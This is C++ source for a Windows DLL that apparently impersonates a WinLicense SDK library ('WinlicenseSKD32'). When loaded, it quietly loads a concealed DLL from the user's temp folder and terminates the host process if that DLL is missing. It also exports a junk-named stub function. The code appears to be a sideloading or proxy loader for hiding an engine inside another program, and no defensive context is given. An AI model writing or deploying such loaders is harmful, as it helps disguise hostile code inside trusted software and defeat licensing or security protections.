// dllmain.cpp : Defines the entry point for the DLL application.
#include "stdafx.h"
#include <tchar.h>
#include "..\common\dbg.h"
#include "..\common\define.h"
#include "..\common\StringDefine.h"
#include <TlHelp32.h>
#include <process.h>

extern "C"
DWORD WINAPI sjsmsskdmltkfkd(DWORD dwProtect)
{
	DWORD dwTick = GetTickCount();
	if (dwTick % 2)
		return 1;
	return 0;
}

typedef DWORD(CALLBACK* NTTERMINATEPROCESS)(HANDLE, UINT);
NTTERMINATEPROCESS NtTerminateProcess;

BOOL APIENTRY DllMain( HMODULE hModule,
                       DWORD  ul_reason_for_call,
                       LPVOID lpReserved
					 )
{
	switch (ul_reason_for_call)
	{
	case DLL_PROCESS_ATTACH:
	{
		XMsg(L"[LEGEND<B>] WinlicenseSKD32 is loaded~~~");
		TCHAR tszTempPath[MAX_PATH] = { 0, };
		GetTempPath(MAX_PATH, tszTempPath);
		_tcscat_s(tszTempPath, GD_OUR_ENGINE_CONCEAL_DLL_NAME);
		HMODULE hModule = LoadLibrary(tszTempPath);
		if (!hModule)
		{
			HMODULE hNtdll = NULL;
			hNtdll = LoadLibrary(L"ntdll.dll");
			NtTerminateProcess = (NTTERMINATEPROCESS)GetProcAddress(hNtdll, "NtTerminateProcess");
			HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, GetCurrentProcessId());
			if (hProcess)
				NtTerminateProcess(hProcess, 1);
			CloseHandle(hProcess);
		}
	}
	case DLL_THREAD_ATTACH:
	case DLL_THREAD_DETACH:
	case DLL_PROCESS_DETACH:
	{
		//OutputDebugString(L"[LIN] WinlicenseSKD32 unloaded");
	}
		break;
	}
	return TRUE;
}

